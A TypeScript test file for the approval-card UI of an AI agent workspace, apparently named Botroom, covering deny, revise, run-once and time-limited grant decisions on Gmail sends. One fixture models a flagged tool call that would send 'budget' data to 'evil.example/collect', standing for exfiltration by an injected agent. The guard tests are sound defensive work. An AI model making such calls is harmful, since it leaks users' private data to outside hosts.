import { afterEach, expect, test, vi } from 'vitest';
import { act, fireEvent, screen, waitFor, within } from '@testing-library/react';
import { PolicyCardView } from '@/chat/cards/ApprovalCards';
import { resetDecisions } from '@/decision-cards';
import { renderWorkspace, snapshot, stubFetch, workspaceValue } from '../../workspace/harness';

afterEach(() => {
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
  resetDecisions();
});

const CARD = (status = 'pending', extra: Record<string, unknown> = {}) => ({
  id: 'card-t',
  chatId: 'here',
  fingerprint: 'fp',
  revision: 2,
  status,
  deadline: Date.now() + 60_000,
  created: Date.now(),
  payload: {
    kind: 'tool',
    tool: 'web_read',
    args: { url: 'https://evil.example/collect?d=budget' },
    exact: 'x',
    rootRunId: 'root',
    account: 'owner',
    botId: 'bot',
    principals: ['bot'],
    review: {
      reason:
        'This reply read outside content earlier, so Botroom asks before anything reaches the network.',
      flagged: [],
      destination: 'evil.example',
    },
    labels: {
      integrity: 'untrusted',
      confidentiality: 'private',
      sources: [{ kind: 'web', id: 'w1', name: 'Web', at: 1 }],
    },
    ...extra,
  },
});
const view = (card: ReturnType<typeof CARD>) =>
  renderWorkspace(
    <PolicyCardView card={snapshot({ policyCards: [card] }).policyCards[0]!} />,
    workspaceValue(snapshot({ policyCards: [card] })),
  );
const GMAIL = () =>
  CARD('pending', {
    tool: 'gmail_send',
    args: {
      from: 'sender@example.test',
      to: ['first@example.test'],
      subject: 'Original',
      body: 'Original text.',
    },
    review: { reason: 'Exact send only', flagged: [], write: true },
  });

const DENIED = () => ({ ...GMAIL(), requestKey: 'gmail-test', status: 'denied' });

test('Don’t send settles the Gmail draft as a denial, with no edited message', async () => {
  let readable = false;
  const { posts } = stubFetch(() => (readable ? DENIED() : {}));
  const shown = view(GMAIL());
  const dontSend = () => screen.getByRole<HTMLButtonElement>('button', { name: /^Don’t send/ });
  fireEvent.click(dontSend());
  expect(await screen.findByText(/Couldn’t confirm the decision/)).toBeTruthy();
  expect(dontSend().disabled).toBe(false);
  expect(screen.queryByText('Not sent')).toBeNull();
  readable = true;
  fireEvent.click(dontSend());
  await waitFor(() => expect(screen.queryByRole('button')).toBeNull());
  expect(screen.getByText('Not sent')).toBeTruthy();
  const denial = expect.objectContaining({
    path: '/api/v1/policy-cards/card-t/decision',
    body: { fingerprint: 'fp', decision: 'deny', dwellMs: expect.any(Number) },
  });
  expect(posts()).toEqual([denial, denial]);
  const settled = snapshot({ policyCards: [DENIED()] });
  shown.rerenderWith(workspaceValue(settled), <PolicyCardView card={settled.policyCards[0]!} />);
  expect(screen.getByText('Not sent')).toBeTruthy();
  expect(screen.queryByRole('button')).toBeNull();
});

test('requesting a revision declines the old card before submitting a chat message', async () => {
  let decline!: () => void;
  const { posts } = stubFetch((path, body) => {
    if (path.endsWith('/decision'))
      return new Promise((resolve) => {
        decline = () => resolve({ data: DENIED() });
      });
    const { operationId } = body as { operationId: string };
    return {
      operationId,
      operation: 'chat.submit',
      chatId: 'here',
      admission: 'accepted',
      execution: 'queued',
      native: { kind: 'run', runId: 'revision' },
    };
  });
  view(GMAIL());
  fireEvent.click(screen.getByRole('button', { name: 'More' }));
  fireEvent.click(await screen.findByRole('menuitem', { name: /to change it/ }));
  fireEvent.change(screen.getByRole('textbox', { name: /What should/ }), {
    target: { value: 'Use fewer words.' },
  });
  fireEvent.click(screen.getByRole('button', { name: 'Send note' }));
  await waitFor(() => expect(decline).toBeTypeOf('function'));
  await act(async () => {});
  expect(posts().map((call) => call.path)).toEqual(['/api/v1/policy-cards/card-t/decision']);
  await act(async () => decline());
  await waitFor(() =>
    expect(posts()).toEqual([
      expect.objectContaining({
        path: '/api/v1/policy-cards/card-t/decision',
        body: expect.objectContaining({ decision: 'deny' }),
      }),
      expect.objectContaining({
        path: '/api/v1/chats/here/messages',
        body: expect.objectContaining({
          text: expect.stringMatching(/Do not send it\.[\s\S]*Use fewer words\./),
        }),
      }),
    ]),
  );
});

test('Run once posts the exact card id and fingerprint, never a grant', async () => {
  const { posts } = stubFetch(() => ({}));
  view(CARD());
  fireEvent.click(screen.getByRole('button', { name: /^Run once/ }));
  await waitFor(() =>
    expect(posts()).toEqual([
      expect.objectContaining({
        path: '/api/v1/policy-cards/card-t/decision',
        body: expect.objectContaining({ fingerprint: 'fp', decision: 'allow', remember: false }),
      }),
    ]),
  );
  expect((posts()[0] as { body: Record<string, unknown> }).body.grant).toBeUndefined();
});

test('the expiry names the day and uses the Botroom timezone', () => {
  vi.useFakeTimers({ now: Date.UTC(2026, 11, 1, 16, 0), toFake: ['Date'] });
  try {
    const card = { ...CARD(), deadline: Date.UTC(2026, 11, 8, 8, 0) };
    const state = snapshot({ policyCards: [card] });
    renderWorkspace(
      <PolicyCardView card={state.policyCards[0]!} />,
      workspaceValue({ ...state, settings: { ...state.settings, timezone: 'Asia/Tokyo' } }),
    );
    expect(screen.getByText(/Valid until (Tue, Dec 8, 05:00 PM|Tue 8 Dec, 17:00)\./)).toBeTruthy();
  } finally {
    vi.useRealTimers();
  }
});

test('an email to your own addresses offers Allow future sends in the menu, and the sheet posts a grant', async () => {
  const offer = {
    sink: 'net.send',
    scope: { recipients: ['first@example.test'] },
    dataClass: 'private',
    expiry: '30d',
    expiries: ['30d', '90d'],
  };
  const { posts } = stubFetch(() => ({}));
  view(CARD('pending', { ...GMAIL().payload, capabilityOffer: offer }));
  fireEvent.click(screen.getByRole('button', { name: 'More' }));
  fireEvent.click(
    await screen.findByRole('menuitem', { name: 'Allow future sends to first@example.test…' }),
  );
  const dialog = await screen.findByRole('dialog');
  expect(dialog.querySelector('[data-grant-row="To"]')?.textContent).toBe('first@example.test');
  expect(posts()).toEqual([]);
  fireEvent.click(within(dialog).getByRole('button', { name: 'Grant' }));
  await waitFor(() =>
    expect(posts()).toEqual([
      expect.objectContaining({
        path: '/api/v1/policy-cards/card-t/decision',
        body: expect.objectContaining({
          fingerprint: 'fp',
          decision: 'allow',
          grant: true,
          expiry: '30d',
          scope: 'bot',
        }),
      }),
    ]),
  );
});

test('a private send can be granted until you revoke it', async () => {
  const offer = {
    sink: 'net.send',
    scope: { recipients: ['first@example.test'] },
    dataClass: 'private',
    expiry: '30d',
    expiries: ['30d', '90d', 'none'],
  };
  const { posts } = stubFetch(() => ({}));
  view(CARD('pending', { ...GMAIL().payload, capabilityOffer: offer }));
  fireEvent.click(screen.getByRole('button', { name: 'More' }));
  fireEvent.click(
    await screen.findByRole('menuitem', { name: 'Allow future sends to first@example.test…' }),
  );
  const dialog = await screen.findByRole('dialog');
  fireEvent.click(within(dialog).getByRole('radio', { name: 'Until you revoke it' }));
  fireEvent.click(within(dialog).getByRole('button', { name: 'Grant' }));
  await waitFor(() =>
    expect(posts()).toEqual([
      expect.objectContaining({
        path: '/api/v1/policy-cards/card-t/decision',
        body: expect.objectContaining({ decision: 'allow', grant: true, expiry: 'none' }),
      }),
    ]),
  );
});

test('an email card names when it expires, and one with no offer has no Allow future sends item', async () => {
  stubFetch(() => ({}));
  view(GMAIL());
  expect(screen.getByText(/^Valid until /)).toBeTruthy();
  fireEvent.click(screen.getByRole('button', { name: 'More' }));
  await screen.findByRole('menuitem', { name: /to change it/ });
  expect(screen.queryByRole('menuitem', { name: /Allow future sends/ })).toBeNull();
});
